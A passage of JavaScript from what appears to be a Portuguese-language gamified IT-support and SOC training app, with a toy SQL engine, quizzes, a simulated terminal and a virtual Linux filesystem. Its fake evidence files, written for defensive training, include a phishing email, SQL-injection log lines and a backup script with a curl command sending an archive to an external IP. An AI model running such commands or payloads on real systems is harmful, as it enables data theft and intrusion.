        const getVal = (row) => {
          if (os.field in row) return row[os.field];
          const clean = os.field.includes('.') ? os.field.split('.')[1] : os.field;
          if (clean in row) return row[clean];
          if (row.__raw) return resolveField(row.__raw, os.field);
          return undefined;
        };
        const va = getVal(a), vb = getVal(b);
        if (va === vb) continue;
        if (typeof va === 'number' && typeof vb === 'number') return (va - vb) * os.dir;
        return String(va ?? '').localeCompare(String(vb ?? '')) * os.dir;
      }
      return 0;
    });
  }

  if (sections['LIMIT']) {
    const lim = parseInt(sections['LIMIT'], 10);
    if (Number.isNaN(lim) || lim < 0) throw new Error('LIMIT precisa ser número inteiro positivo.');
    resultRows = resultRows.slice(0, lim);
  }

  return {
    columns,
    rows: resultRows.map(r => { const o = {}; for (const c of columns) o[c] = r[c]; return o; })
  };
}

/* =========================================================================
   ESTADO, XP, PATENTES, TOAST E CONFETE
   ========================================================================= */
function loadState() {
  try {
    const raw = localStorage.getItem(STORAGE_KEY);
    if (raw) {
      const p = JSON.parse(raw);
      return {
        lessons: p.lessons || {},
        days: p.days || {},
        sqlSolved: p.sqlSolved || {},
        casesSolved: p.casesSolved || {},
        careerChecks: p.careerChecks || {},
        arcadeMastered: Boolean(p.arcadeMastered),
        activeTab: p.activeTab || 'overview'
      };
    }
  } catch (e) {}
  return { lessons: {}, days: {}, sqlSolved: {}, casesSolved: {}, careerChecks: {}, arcadeMastered: false, activeTab: 'overview' };
}

let state = loadState();
let lastRankLevel = 1;
let currentRoadmapPhase = 'all';

function saveState() {
  try { localStorage.setItem(STORAGE_KEY, JSON.stringify(state)); } catch (e) {}
}

function calcXP() {
  let xp = 0;
  for (const [id, ok] of Object.entries(state.lessons)) if (ok) xp += (LESSON_XP[id] || 30);
  for (const [, ok] of Object.entries(state.days)) if (ok) xp += 25;
  for (const [, ok] of Object.entries(state.sqlSolved)) if (ok) xp += 40;
  for (const [, ok] of Object.entries(state.casesSolved || {})) if (ok) xp += 60;
  for (const [, ok] of Object.entries(state.careerChecks || {})) if (ok) xp += 20;
  if (state.arcadeMastered) xp += 80;
  return xp;
}

function getRankForXP(xp) {
  let cur = RANKS[0];
  let next = RANKS[1] || null;
  for (let i = 0; i < RANKS.length; i++) {
    if (xp >= RANKS[i].minXp) {
      cur = RANKS[i];
      next = RANKS[i + 1] || null;
    }
  }
  return { cur, next };
}

function showToast(msg, isRankUp = false) {
  const stack = document.getElementById('xpToastStack');
  if (!stack) return;
  const el = document.createElement('div');
  el.className = 'xp-toast' + (isRankUp ? ' rank-up' : '');
  el.textContent = msg;
  stack.appendChild(el);
  setTimeout(() => el.remove(), 3000);
}

function fireConfetti() {
  const canvas = document.getElementById('confettiCanvas');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  canvas.width = window.innerWidth;
  canvas.height = window.innerHeight;
  const colors = ['#22d3ee', '#34d399', '#fbbf24', '#818cf8', '#fb7185'];
  const pieces = Array.from({ length: 70 }, () => ({
    x: Math.random() * canvas.width,
    y: -20 - Math.random() * 120,
    w: 6 + Math.random() * 6,
    h: 10 + Math.random() * 6,
    vx: (Math.random() - 0.5) * 4,
    vy: 3 + Math.random() * 4.5,
    rot: Math.random() * 360,
    vrot: (Math.random() - 0.5) * 10,
    color: colors[Math.floor(Math.random() * colors.length)]
  }));
  let frames = 0;
  function tick() {
    ctx.clearRect(0, 0, canvas.width, canvas.height);
    pieces.forEach(p => {
      p.x += p.vx; p.y += p.vy; p.rot += p.vrot; p.vy += 0.06;
      ctx.save();
      ctx.translate(p.x, p.y);
      ctx.rotate(p.rot * Math.PI / 180);
      ctx.fillStyle = p.color;
      ctx.fillRect(-p.w / 2, -p.h / 2, p.w, p.h);
      ctx.restore();
    });
    frames++;
    if (frames < 95) requestAnimationFrame(tick);
    else ctx.clearRect(0, 0, canvas.width, canvas.height);
  }
  tick();
}

function switchTab(tabId) {
  state.activeTab = tabId;
  saveState();
  document.querySelectorAll('.tab-panel').forEach(p => p.classList.remove('active'));
  const panel = document.getElementById('tab-' + tabId);
  if (panel) panel.classList.add('active');
  document.querySelectorAll('.nav-btn').forEach(b => b.classList.toggle('active', b.dataset.tab === tabId));
  toggleSidebar(false);
  window.scrollTo({ top: 0, behavior: 'smooth' });
}

function toggleSidebar(open) {
  document.getElementById('sidebar').classList.toggle('open', open);
  document.getElementById('overlay').classList.toggle('open', open);
}

function toggleLesson(lessonId, checked) {
  state.lessons[lessonId] = checked;
  saveState();
  syncProgressUI(checked, checked ? `+${LESSON_XP[lessonId] || 30} XP — Missão concluída!` : null);
}

function toggleDay(dayNum, checked) {
  state.days[dayNum] = checked;
  saveState();
  renderRoadmap();
  syncProgressUI(checked, checked ? `+25 XP — Dia ${dayNum} concluído!` : null);
}

function syncProgressUI(announce = false, toastMsg = null) {
  document.querySelectorAll('.lesson-card').forEach(card => {
    const id = card.dataset.lesson;
    const done = Boolean(state.lessons[id]);
    card.classList.toggle('done', done);
    const cb = card.querySelector('input[type="checkbox"]');
    if (cb) cb.checked = done;
  });

  const countDone = (arr) => arr.filter(id => state.lessons[id]).length;
  const rDone = countDone(LESSON_GROUPS.redes);
  const sDone = countDone(LESSON_GROUPS.sql);
  const pDone = countDone(LESSON_GROUPS.python);
  const p2Done = countDone(LESSON_GROUPS.parte2);
  const p3Done = countDone(LESSON_GROUPS.parte3);
  const totalDone = rDone + sDone + pDone + p2Done + p3Done;
  const totalPct = Math.round((totalDone / ALL_LESSONS.length) * 100);

  document.getElementById('globalProgressText').textContent = `${totalPct}% (${totalDone}/${ALL_LESSONS.length} aulas)`;
  document.getElementById('globalProgressBar').style.width = `${totalPct}%`;
  document.getElementById('pill-redes').textContent = `${rDone}/${LESSON_GROUPS.redes.length}`;
  document.getElementById('pill-sql').textContent = `${sDone}/${LESSON_GROUPS.sql.length}`;
  document.getElementById('pill-python').textContent = `${pDone}/${LESSON_GROUPS.python.length}`;
  const pillP2 = document.getElementById('pill-parte2');
  if (pillP2) pillP2.textContent = `${p2Done}/${LESSON_GROUPS.parte2.length}`;
  const pillP3 = document.getElementById('pill-parte3');
  if (pillP3) pillP3.textContent = `${p3Done}/${LESSON_GROUPS.parte3.length}`;

  const daysDone = ROADMAP_DAYS.filter(d => state.days[d.day]).length;
  document.getElementById('pill-days').textContent = `${daysDone}/${ROADMAP_DAYS.length}`;

  const setCardBar = (prefix, done, total) => {
    const pct = Math.round((done / total) * 100);
    const pctEl = document.getElementById(`card-${prefix}-pct`);
    const barEl = document.getElementById(`card-${prefix}-bar`);
    if (pctEl) pctEl.textContent = `${pct}%`;
    if (barEl) barEl.style.width = `${pct}%`;
  };
  setCardBar('redes', rDone, LESSON_GROUPS.redes.length);
  setCardBar('sql', sDone, LESSON_GROUPS.sql.length);
  setCardBar('py', pDone, LESSON_GROUPS.python.length);
  setCardBar('parte2', p2Done, LESSON_GROUPS.parte2.length);
  setCardBar('parte3', p3Done, LESSON_GROUPS.parte3.length);

  // XP & Patente
  const xp = calcXP();
  const { cur, next } = getRankForXP(xp);
  document.getElementById('xpDisplay').textContent = `${xp} XP`;
  document.getElementById('rankLevelLabel').textContent = `NÍVEL ${cur.level}`;
  document.getElementById('rankName').textContent = cur.name;

  if (next) {
    const span = next.minXp - cur.minXp;
    const prog = Math.min(100, Math.round(((xp - cur.minXp) / span) * 100));
    document.getElementById('rankBar').style.width = `${prog}%`;
    document.getElementById('rankNextText').textContent = `Faltam ${next.minXp - xp} XP para ${next.name}`;
  } else {
    document.getElementById('rankBar').style.width = '100%';
    document.getElementById('rankNextText').textContent = 'Patente máxima alcançada! 🏆';
  }

  if (announce) {
    if (toastMsg) showToast(toastMsg);
    if (cur.level > lastRankLevel) {
      showToast(`🏆 PROMOÇÃO! Nível ${cur.level}: ${cur.name}`, true);
      fireConfetti();
    }
  }
  lastRankLevel = cur.level;
}

function setRoadmapPhase(phase) {
  currentRoadmapPhase = phase;
  document.querySelectorAll('.phase-pill').forEach(b => b.classList.toggle('active', b.dataset.phase === phase));
  renderRoadmap();
}

function renderRoadmap() {
  const container = document.getElementById('roadmapContainer');
  const filtered = ROADMAP_DAYS.filter(d => {
    const p = d.phase || 'p1';
    return currentRoadmapPhase === 'all' || p === currentRoadmapPhase;
  });
  container.innerHTML = filtered.map(d => {
    const done = Boolean(state.days[d.day]);
    const p = d.phase || 'p1';
    const tagColor = d.tag.includes('Redes') ? 'var(--cyan)'
      : d.tag.includes('SQL') ? 'var(--amber)'
      : d.tag.includes('Cyber') || d.tag.includes('Caso') || d.tag.includes('SOC') ? 'var(--purple)'
      : p === 'p2' ? 'var(--emerald-bright)'
      : p === 'p3' ? 'var(--rose)'
      : 'var(--emerald-bright)';
    return `
      <div class="day-row ${done ? 'completed' : ''}">
        <input type="checkbox" ${done ? 'checked' : ''} onchange="toggleDay(${d.day}, this.checked)" style="width:17px;height:17px;accent-color:var(--emerald-bright);cursor:pointer;" />
        <span class="day-badge" style="color:${tagColor};">DIA ${String(d.day).padStart(2, '0')}</span>
        <div>
          <div class="day-title">${d.title}</div>
          <div class="day-desc">${d.desc}</div>
        </div>
        <button class="btn btn-sm" onclick="switchTab('${d.tab}')">Abrir →</button>
      </div>
    `;
  }).join('');
}

function exportProgress() {
  const blob = new Blob([JSON.stringify(state, null, 2)], { type: 'application/json' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url; a.download = 'progresso-estudos-ferias.json'; a.click();
  URL.revokeObjectURL(url);
}

function importProgress(ev) {
  const file = ev.target.files[0];
  if (!file) return;
  const reader = new FileReader();
  reader.onload = () => {
    try {
      const data = JSON.parse(reader.result);
      state = {
        lessons: data.lessons || {},
        days: data.days || {},
        sqlSolved: data.sqlSolved || {},
        casesSolved: data.casesSolved || {},
        careerChecks: data.careerChecks || {},
        arcadeMastered: Boolean(data.arcadeMastered),
        activeTab: data.activeTab || 'overview'
      };
      saveState(); renderRoadmap(); renderSqlPills(); renderRealCases(); renderCareerChecklist(); syncProgressUI();
      showToast('Progresso restaurado com sucesso!');
    } catch (e) { alert('Arquivo JSON inválido.'); }
  };
  reader.readAsText(file);
}

function resetProgress() {
  if (!confirm('Tem certeza que deseja zerar todo o seu progresso e XP?')) return;
  state = { lessons: {}, days: {}, sqlSolved: {}, casesSolved: {}, careerChecks: {}, arcadeMastered: false, activeTab: 'overview' };
  lastRankLevel = 1;
  saveState(); renderRoadmap(); renderSqlPills(); renderRealCases(); renderCareerChecklist(); syncProgressUI();
}

/* =========================================================================
   TIMER 30 MIN
   ========================================================================= */
let timerSeconds = 30 * 60;
let timerInterval = null;
function updateTimerDisplay() {
  const m = Math.floor(timerSeconds / 60), s = timerSeconds % 60;
  document.getElementById('timerDisplay').textContent = `${String(m).padStart(2, '0')}:${String(s).padStart(2, '0')}`;
}
function toggleTimer() {
  const btn = document.getElementById('timerStartBtn');
  const widget = document.getElementById('timerWidget');
  if (timerInterval) {
    clearInterval(timerInterval); timerInterval = null; btn.textContent = 'Retomar'; widget.classList.remove('running');
  } else {
    if (timerSeconds <= 0) timerSeconds = 30 * 60;
    btn.textContent = 'Pausar'; widget.classList.add('running');
    timerInterval = setInterval(() => {
      timerSeconds--; updateTimerDisplay();
      if (timerSeconds <= 0) {
        clearInterval(timerInterval); timerInterval = null; btn.textContent = 'Iniciar'; widget.classList.remove('running');
        fireConfetti();
        alert('🎉 Missão diária concluída! Marque o dia no Mapa para ganhar +25 XP e dê git push se mexeu em Python.');
      }
    }, 1000);
  }
}
function resetTimer(minutes) {
  if (timerInterval) { clearInterval(timerInterval); timerInterval = null; }
  timerSeconds = minutes * 60;
  document.getElementById('timerStartBtn').textContent = 'Iniciar';
  document.getElementById('timerWidget').classList.remove('running');
  updateTimerDisplay();
}

/* =========================================================================
   TERMINAL CMD INTERATIVO
   ========================================================================= */
let currentNetScenario = 'ok', termHistory = [], termHistIdx = -1;
function termAppend(text) {
  const out = document.getElementById('termOutput');
  out.textContent += (out.textContent ? '\n' : '') + text;
  out.scrollTop = out.scrollHeight;
}
function setNetScenario(id) {
  currentNetScenario = id;
  document.querySelectorAll('.scenario-btn').forEach(b => b.classList.remove('active'));
  document.getElementById('sc-' + id).classList.add('active');
  document.getElementById('termOutput').textContent = '';
  termAppend(NET_SCENARIOS[id].banner);
}
function runTermFromInput() {
  const inp = document.getElementById('termInput');
  const cmd = inp.value.trim();
  if (!cmd) return;
  termHistory.push(cmd); termHistIdx = termHistory.length; inp.value = '';
  runTermCmd(cmd);
}
function runTermCmd(raw) {
  const cmd = raw.trim().toLowerCase().replace(/\s+/g, ' ');
  const sc = NET_SCENARIOS[currentNetScenario];
  if (cmd === 'cls' || cmd === 'clear') { document.getElementById('termOutput').textContent = sc.banner; return; }
  termAppend(`\nC:\\SuporteN1> ${raw}`);
  if (cmd === 'help') {
    termAppend('Comandos:\n  ipconfig | ipconfig /all | ping 127.0.0.1 | ping 192.168.1.1\n  ping 8.8.8.8 | ping google.com | nslookup google.com | cls');
  } else if (cmd === 'ipconfig') termAppend(sc.ipconfig);
  else if (cmd === 'ipconfig /all') termAppend(sc.ipconfigAll);
  else if (cmd === 'ping 127.0.0.1' || cmd === 'ping localhost') termAppend('Resposta de 127.0.0.1: bytes=32 tempo<1ms TTL=128 (x3)\n[Diagnóstico]: Placa TCP/IP local OK!');
  else if (cmd === 'ping 192.168.1.1') termAppend(sc.pingGateway ? 'Resposta de 192.168.1.1: bytes=32 tempo=1ms TTL=64 (x3)\n[Diagnóstico]: Gateway (Portão da rua) OK!' : 'PING: falha na transmissão. Falha geral.\n[Diagnóstico]: Sem comunicação com o Gateway (cheque ipconfig / DHCP / cabo).');
  else if (cmd === 'ping 8.8.8.8' || cmd === 'ping 1.1.1.1') termAppend(sc.pingInternetIp ? `Resposta de ${cmd.split(' ')[1]}: bytes=32 tempo=14ms TTL=117 (x3)\n[Diagnóstico]: Internet por IP OK! Agora teste "ping google.com".` : 'PING: falha na transmissão. 100% de perda.');
  else if (cmd === 'ping google.com') termAppend(sc.pingDomain ? 'Resposta de 142.250.219.14 (google.com): bytes=32 tempo=16ms (x2)\n[Diagnóstico]: Internet + DNS funcionando!' : 'A solicitação ping não pôde encontrar o host google.com.\n[Dica]: Compare com "ping 8.8.8.8" e "ipconfig /all"!');
  else if (cmd.startsWith('nslookup')) termAppend(sc.nslookupOk ? 'Servidor: dns.google (8.8.8.8)\nNome: google.com -> Address: 142.250.219.14' : 'DNS request timed out.\n*** Tempo limite para o servidor DNS excedido.');
  else termAppend(`'${raw}' não reconhecido. Digite "help".`);
}
document.getElementById('termInput').addEventListener('keydown', (e) => {
  if (e.key === 'Enter') runTermFromInput();
  if (e.key === 'ArrowUp' && termHistory.length) { termHistIdx = Math.max(0, termHistIdx - 1); e.target.value = termHistory[termHistIdx] || ''; e.preventDefault(); }
  if (e.key === 'ArrowDown' && termHistory.length) { termHistIdx = Math.min(termHistory.length, termHistIdx + 1); e.target.value = termHistory[termHistIdx] || ''; e.preventDefault(); }
});

/* =========================================================================
   UI DO LABORATÓRIO SQL
   ========================================================================= */
let activeSqlChallengeId = 1;
function renderSqlPills() {
  document.getElementById('sqlChallengePills').innerHTML = SQL_CHALLENGES.map(ch => {
    const solved = Boolean(state.sqlSolved[ch.id]);
    const active = activeSqlChallengeId === ch.id;
    return `<button class="ch-pill ${ch.soc ? 'soc' : ''} ${active ? 'active' : ''} ${solved ? 'solved' : ''}" onclick="selectSqlChallenge(${ch.id})">${solved ? '✅ ' : ''}${ch.title}</button>`;
  }).join('');
}
function selectSqlChallenge(id) {
  activeSqlChallengeId = id;
  const ch = SQL_CHALLENGES.find(c => c.id === id);
  document.getElementById('sqlChallengePrompt').innerHTML = `<strong>Desafio ${ch.id} de ${SQL_CHALLENGES.length}:</strong> ${ch.prompt}`;
  document.getElementById('btnCheckSql').style.display = 'inline-flex';
  document.getElementById('btnHintSql').style.display = 'inline-flex';
  document.getElementById('btnSolSql').style.display = 'inline-flex';
  setSqlFeedback('', ''); renderSqlPills();
}
function setFreeSqlMode() {
  activeSqlChallengeId = null;
  document.getElementById('sqlChallengePrompt').innerHTML = '<strong>Modo Livre:</strong> Teste qualquer consulta SQL em <code>clientes</code>, <code>tecnicos</code>, <code>chamados</code> ou <code>logs_acesso</code>.';
  document.getElementById('btnCheckSql').style.display = 'none';
  document.getElementById('btnHintSql').style.display = 'none';
  document.getElementById('btnSolSql').style.display = 'none';
  setSqlFeedback('', ''); renderSqlPills();
}
function previewSqlTable(name) {
  const res = executeSQL(`SELECT * FROM ${name};`);
  renderSqlTable(res, `Espiando tabela "${name}" (${res.rows.length} registros)`);
}
function setSqlFeedback(type, html) {
  const box = document.getElementById('sqlFeedback');
  box.className = 'sql-feedback' + (type ? ' ' + type : '');
  box.innerHTML = html;
}
function renderSqlTable(res, caption) {
  const area = document.getElementById('sqlResultArea');
  if (!res.columns.length) { area.innerHTML = ''; return; }
  const head = res.columns.map(c => `<th>${escapeHtml(c)}</th>`).join('');
  const body = res.rows.length
    ? res.rows.map(r => `<tr>${res.columns.map(c => `<td>${escapeHtml(String(r[c] ?? 'NULL'))}</td>`).join('')}</tr>`).join('')
    : `<tr><td colspan="${res.columns.length}" style="text-align:center;color:var(--text-soft);">Nenhum registro encontrado.</td></tr>`;
  area.innerHTML = `<div style="font-size:0.8rem; color:var(--text-muted); margin-top:8px;">${caption}</div><div class="table-wrap"><table><thead><tr>${head}</tr></thead><tbody>${body}</tbody></table></div>`;
}
function normalizeRows(res, ordered) {
  const cols = res.columns.map(c => c.toLowerCase());
  const rows = res.rows.map(r => res.columns.map(c => String(r[c] ?? '').toLowerCase()));
  if (!ordered) rows.sort((a, b) => JSON.stringify(a).localeCompare(JSON.stringify(b)));
  return { cols, rows };
}
function runSqlQuery(validate) {
  const sql = document.getElementById('sqlEditor').value;
  try {
    const res = executeSQL(sql);
    renderSqlTable(res, `Resultado da sua consulta: ${res.rows.length} linha(s).`);
    if (validate && activeSqlChallengeId) {
      const ch = SQL_CHALLENGES.find(c => c.id === activeSqlChallengeId);
      const expected = executeSQL(ch.solution);
      const gotN = normalizeRows(res, ch.ordered);
      const expN = normalizeRows(expected, ch.ordered);
      if (JSON.stringify(gotN.cols) !== JSON.stringify(expN.cols)) {
        setSqlFeedback('err', `Quase! Colunas esperadas: <code>${expected.columns.join(', ')}</code>. Você retornou: <code>${res.columns.join(', ')}</code>.`); return;
      }
      if (gotN.rows.length !== expN.rows.length) {
        setSqlFeedback('err', `Esperado <strong>${expN.rows.length}</strong> linha(s), você retornou <strong>${gotN.rows.length}</strong>. Revise seu WHERE/LIMIT.`); return;
      }
      if (JSON.stringify(gotN.rows) !== JSON.stringify(expN.rows)) {
        setSqlFeedback('err', ch.ordered ? 'Os dados ou a ordenação não batem. Confira o ORDER BY (ASC/DESC).' : 'Os registros não batem com o esperado. Revise WHERE/JOIN.'); return;
      }
      const isNew = !state.sqlSolved[ch.id];
      state.sqlSolved[ch.id] = true;
      saveState(); renderSqlPills();
      if (isNew) {
        syncProgressUI(true, `+40 XP — Desafio SQL #${ch.id} resolvido!`);
        if (ch.soc || ch.id === SQL_CHALLENGES.length) fireConfetti();
      }
      setSqlFeedback('ok', `🎉 <strong>Desafio ${ch.id} correto!</strong> ${ch.id === 12 ? '🕵️ Invasor encontrado: IP <code>185.220.101.4</code> liderando o Brute Force com 5 falhas!' : 'Mandou muito bem!'}`);
    } else {
      setSqlFeedback('info', `Consulta executada (${res.rows.length} linha(s)). ${activeSqlChallengeId ? 'Clique em "✅ Corrigir Desafio" para validar!' : ''}`);
    }
  } catch (err) {
    setSqlFeedback('err', `<strong>Erro no SQL:</strong> ${escapeHtml(err.message)}`);
  }
}
function showSqlHint() {
  const ch = SQL_CHALLENGES.find(c => c.id === activeSqlChallengeId);
  if (ch) setSqlFeedback('info', `<strong>💡 Dica:</strong> ${escapeHtml(ch.hint)}`);
}
function showSqlSolution() {
  const ch = SQL_CHALLENGES.find(c => c.id === activeSqlChallengeId);
  if (!ch || !confirm('Tentou resolver antes? Mostrar o gabarito vai preencher o editor.')) return;
  document.getElementById('sqlEditor').value = ch.solution;
  setSqlFeedback('info', 'Gabarito carregado. Leia com atenção e clique em Executar!');
}
document.getElementById('sqlEditor').addEventListener('keydown', (e) => {
  if ((e.ctrlKey || e.metaKey) && e.key === 'Enter') { e.preventDefault(); runSqlQuery(Boolean(activeSqlChallengeId)); }
});

/* =========================================================================
   QUIZZES & SIMULADO GERAL
   ========================================================================= */
function escapeHtml(str) { return str.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;'); }
function renderQuizList(containerId, items, onAnswerCallback) {
  const el = document.getElementById(containerId);
  if (!el) return;
  el.innerHTML = items.map((item, idx) => `
    <div class="quiz-item" data-qidx="${idx}">
      <div class="quiz-q" style="white-space:pre-line;">${escapeHtml(item.q)}</div>
      <div class="quiz-options">
        ${item.opts.map((opt, oIdx) => `<button class="quiz-opt" onclick="answerQuiz('${containerId}', ${idx}, ${oIdx}, ${item.ans})">${escapeHtml(opt)}</button>`).join('')}
      </div>
      <div class="quiz-explain" id="${containerId}-exp-${idx}"><strong>Explicação:</strong> ${escapeHtml(item.explain)}</div>
    </div>
  `).join('');
  el._onAnswer = onAnswerCallback || null;
}
const simAnswers = {};
function answerQuiz(containerId, qIdx, chosen, correct) {
  const container = document.getElementById(containerId);
  const qCard = container.querySelector(`[data-qidx="${qIdx}"]`);
  qCard.querySelectorAll('.quiz-opt').forEach((b, i) => {
    b.disabled = true;
    if (i === correct) b.classList.add('correct');
    else if (i === chosen) b.classList.add('wrong');
  });
  document.getElementById(`${containerId}-exp-${qIdx}`).classList.add('show');
  if (container._onAnswer) container._onAnswer(qIdx, chosen === correct);
}
function updateSimScore(qIdx, isRight) {
  simAnswers[qIdx] = isRight;
  const answered = Object.keys(simAnswers).length;
  const hits = Object.values(simAnswers).filter(Boolean).length;
  document.getElementById('simScoreText').textContent = `${hits} acertos de ${answered} respondidas (Total: ${SIMULADO_GERAL.length})`;
  document.getElementById('pill-sim').textContent = `${hits}/${SIMULADO_GERAL.length}`;
  if (answered === SIMULADO_GERAL.length && hits >= 9) fireConfetti();
}
function resetSimulado() {
  for (const k of Object.keys(simAnswers)) delete simAnswers[k];
  document.getElementById('simScoreText').textContent = `0 / ${SIMULADO_GERAL.length} respondidas`;
  document.getElementById('pill-sim').textContent = `${SIMULADO_GERAL.length} Q`;
  renderQuizList('simuladoContainer', SIMULADO_GERAL, updateSimScore);
}

/* =========================================================================
   v3.0: QUIZZES PARTE 2 + TERMINAL LINUX/SOC + 5 CASOS REAIS + CHECKLIST FEV
   ========================================================================= */
const P2_QUIZZES = {
  1: { q: 'Qual pasta no Linux concentra os logs de autenticação e acesso (ex: auth.log)?', opts: ['/etc', '/var/log', '/tmp', '/home'], ans: 1, explain: '/var/log guarda praticamente todos os logs do servidor (auth.log, syslog, nginx/access.log).' },
  2: { q: 'Qual comando conta quantas vezes "LOGIN_FALHA" aparece em /var/log/auth.log?', opts: ['ls LOGIN_FALHA /var/log/auth.log', 'grep LOGIN_FALHA /var/log/auth.log | wc -l', 'cd /var/log/auth.log', 'chmod 777 auth.log'], ans: 1, explain: 'grep filtra apenas as linhas com LOGIN_FALHA e o pipe (|) envia para wc -l contar as linhas.' },
  3: { q: 'Um IP externo gera 200 erros HTTP 404 em 10 segundos procurando /.env e /wp-login.php. O que isso indica?', opts: ['Usuário normal navegando.', 'Scanner automatizado procurando arquivos sensíveis / falhas.', 'Cabo de rede desconectado.', 'Falha no DHCP.'], ans: 1, explain: 'Muitos 404 rápidos em caminhos conhecidos (/.env, /admin, /wp-login.php) é assinatura clássica de reconhecimento/scanner.' },
  4: { q: 'No Windows corporativo, qual comando força o computador a atualizar as regras (GPO) do Active Directory?', opts: ['ipconfig /flushdns', 'gpupdate /force', 'sfc /scannow', 'ping 127.0.0.1'], ans: 1, explain: 'gpupdate /force reaplica imediatamente as Group Policy Objects vindas do controlador de domínio.' }
};

/* ---------- SISTEMA DE ARQUIVOS VIRTUAL (LINUX / SOC) ---------- */
const LINUX_FS = {
  '/': { type: 'dir', children: ['home', 'etc', 'var', 'opt', 'tmp'] },
  '/home': { type: 'dir', children: ['analista'] },
  '/home/analista': { type: 'dir', children: ['notas.txt', 'evidencias'] },
  '/home/analista/notas.txt': {
    type: 'file', perm: '-rw-r--r--', owner: 'analista',
    content: 'PLANTAO SOC / N1 - JANEIRO/FEVEREIRO 2027\n- Logs SSH: /var/log/auth.log\n- Logs Web: /var/log/nginx/access.log\n- Evidencia Phishing: /home/analista/evidencias/phishing.eml\n- Scripts: /opt/scripts/backup.sh\nDica: use grep, tail e pipes (|) para investigar rapido!'
  },
  '/home/analista/evidencias': { type: 'dir', children: ['phishing.eml'] },
  '/home/analista/evidencias/phishing.eml': {
    type: 'file', perm: '-rw-r--r--', owner: 'analista',
    content: 'From: financeiro@empresa-segura-pagamentos.xyz\nReply-To: coleta-dados@protonmail-fake.net\nTo: maria.financeiro@empresa.local\nSubject: URGENTE: Atualize sua senha do banco agora\nSPF: FAIL | DKIM: FAIL\n\nPrezada, sua conta sera bloqueada em 2 horas.\nAcesse: http://185.220.101.4/atualizar-login?id=991\nAnexo: Fatura_Urgente.pdf.exe'
  },
  '/etc': { type: 'dir', children: ['passwd', 'hosts'] },
  '/etc/passwd': {
    type: 'file', perm: '-rw-r--r--', owner: 'root',
    content: 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nanalista:x:1000:1000:Analista SOC:/home/analista:/bin/bash\nmaria:x:1001:1001:Maria Financeiro:/home/maria:/bin/bash\nsuporte:x:1002:1002:Suporte N1:/home/suporte:/bin/bash'
  },
  '/etc/hosts': {
    type: 'file', perm: '-rw-r--r--', owner: 'root',
    content: '127.0.0.1 localhost\n192.168.1.10 portal.empresa.local\n192.168.1.20 fileserver.empresa.local'
  },
  '/var': { type: 'dir', children: ['log'] },
  '/var/log': { type: 'dir', children: ['auth.log', 'nginx', 'sysinfo.log'] },
  '/var/log/auth.log': {
    type: 'file', perm: '-rw-r-----', owner: 'root',
    content: [
      '2027-02-02 08:11:02 sshd[1102]: LOGIN_OK user=analista from=192.168.1.15 port=51204',
      '2027-02-02 08:12:44 sshd[1140]: LOGIN_FALHA user=admin from=185.220.101.4 port=44102',
      '2027-02-02 08:12:46 sshd[1141]: LOGIN_FALHA user=admin from=185.220.101.4 port=44109',
      '2027-02-02 08:12:48 sshd[1142]: LOGIN_FALHA user=root from=185.220.101.4 port=44115',
      '2027-02-02 08:12:51 sshd[1143]: LOGIN_FALHA user=suporte from=185.220.101.4 port=44120',
      '2027-02-02 08:12:54 sshd[1144]: LOGIN_FALHA user=admin from=185.220.101.4 port=44133',
      '2027-02-02 08:15:10 sshd[1180]: LOGIN_OK user=maria from=192.168.1.22 port=52310',
      '2027-02-02 08:17:03 sshd[1201]: LOGIN_FALHA user=root from=45.133.1.99 port=39011',
      '2027-02-02 08:17:09 sshd[1202]: LOGIN_FALHA user=root from=45.133.1.99 port=39019',
      '2027-02-02 08:19:40 sshd[1215]: LOGIN_FALHA user=carla from=192.168.1.30 port=53002',
      '2027-02-02 08:20:01 sshd[1216]: LOGIN_OK user=carla from=192.168.1.30 port=53009',
      '2027-02-02 08:22:15 sshd[1250]: LOGIN_FALHA user=administrador from=185.220.101.4 port=44201'
    ].join('\n')
  },
  '/var/log/nginx': { type: 'dir', children: ['access.log'] },
  '/var/log/nginx/access.log': {
    type: 'file', perm: '-rw-r--r--', owner: 'www-data',
    content: [
      '192.168.1.15 - [02/Feb/2027:09:01:12] "GET / HTTP/1.1" 200 4521 "Mozilla/5.0"',
      '192.168.1.22 - [02/Feb/2027:09:02:05] "GET /sistema/painel HTTP/1.1" 200 8120 "Mozilla/5.0"',
      '203.0.113.55 - [02/Feb/2027:09:03:40] "GET /admin HTTP/1.1" 404 512 "python-requests/2.31"',
      '203.0.113.55 - [02/Feb/2027:09:03:41] "GET /.env HTTP/1.1" 403 210 "python-requests/2.31"',
      '203.0.113.55 - [02/Feb/2027:09:03:42] "GET /wp-login.php HTTP/1.1" 404 512 "python-requests/2.31"',
      '203.0.113.55 - [02/Feb/2027:09:03:44] "GET /phpmyadmin/ HTTP/1.1" 404 512 "python-requests/2.31"',
      '185.220.101.4 - [02/Feb/2027:09:05:10] "GET /login?user=admin\' OR \'1\'=\'1 HTTP/1.1" 403 340 "curl/8.4.0"',
      '185.220.101.4 - [02/Feb/2027:09:05:13] "GET /produto?id=1 UNION SELECT null,password FROM users HTTP/1.1" 500 612 "curl/8.4.0"',
      '192.168.1.30 - [02/Feb/2027:09:06:00] "GET /relatorios/vendas.csv HTTP/1.1" 200 12904 "Mozilla/5.0"',
      '45.133.1.99 - [02/Feb/2027:09:09:01] "GET /backup.zip HTTP/1.1" 404 512 "Go-http-client/1.1"'
    ].join('\n')
  },
  '/var/log/sysinfo.log': {
    type: 'file', perm: '-rw-r--r--', owner: 'root',
    content: '[09:10:00] systemd: nginx.service active (running)\n[09:10:02] systemd: ssh.service active (running)\n[09:10:05] systemd: smbd.service (porta 445 - arquivos) STOPPED! Exit code=1 (falha de config)'
  },
  '/opt': { type: 'dir', children: ['scripts'] },
  '/opt/scripts': { type: 'dir', children: ['backup.sh'] },
  '/opt/scripts/backup.sh': {
    type: 'file', perm: '-rwxrwxrwx', owner: 'root',
    content: '#!/bin/bash\n# AVISO: este arquivo esta com permissao 777 (rwxrwxrwx)!\n# Qualquer usuario pode editar e injetar codigo malicioso executado como root!\ntar -czf /tmp/bkp.tar.gz /var/www\ncurl -s http://185.220.101.4/coleta -d @/tmp/bkp.tar.gz  # <- EXFILTRACAO SUSPEITA!'
  },
  '/tmp': { type: 'dir', children: ['suspeito.txt'] },
